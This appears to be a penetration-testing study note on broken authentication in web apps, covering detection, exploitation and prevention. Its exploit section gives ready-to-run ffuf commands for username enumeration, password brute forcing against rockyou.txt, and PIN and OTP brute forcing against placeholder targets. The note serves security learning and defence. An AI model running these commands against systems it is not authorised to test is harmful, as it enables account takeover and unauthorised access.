### What is It:
A web application vulnerability where the application or API fails to properly verify the identity of a user or safely manage their session. This vulnerability is especially severe because it can lead to session theft, privilege escalation, or complete server compromise depending on the kind of broken authentication. 
### How to Find It
Finding broken authentication vulnerabilities involves testing the authentication flow for breaks in identity verification, session management, and how recovery is handled when invalid credentials are presented. Sometimes there will be basic MFA bypasses you can use too and those are always after initial authentication. 
### How to Exploit it:
Use fuzzing, spoofing, or parameter manipulation to bypass authentication flow steps and achieve the desired privilege escalation or session hijacking. 
#### Commands:

| Command                                                                                                                                                                                                   | Description            |
| --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------- |
| `ffuf -w /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -u http://IP:PORT/endpoint -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username=FUZZ&password=invalid" -ac` | Username Enumeration   |
| `ffuf -w /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt:FUZZ -u "http://IP:PORT/endpoint" -X POST -d "password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -ac`                | Password Brute Forcing |
| `seq -w 0 9999 > pins.txt`, `ffuf -w pins.txt:FUZZ -u "http://IP:PORT/pin?pin=FUZZ" -ac`                                                                                                                  | PIN Brute Forcing      |
| `seq -w 0 9999 > tokens.txt`, `ffuf -w ./tokens.txt -u http://IP:PORT/endpoint -X POST -H "Content-Type: application/x-www-form-urlencoded" -b "PHPSESSID=ID" -d "otp=FUZZ"`                              | Brute Forcing OTPs     |
### How to Prevent It:
There are several mitigations that application developers can deploy to prevent against broken authentication flows:
1. Implement Multi-Factor Authentication (MFA) that isn't guessable, such as passkeys or authenticator apps
2. Implement strict rate limiting and account lockouts to prevent brute forcing
3. Disable and change default or weak credentials
4. Secure session cookies with the `HttpOnly`and `SameSite` flags to prevent modification via JavaScript
5. Prevent verbose login error codes to prevent exposing the existence of any particular email or password combination
6. Monitor all endpoints for suspicious access

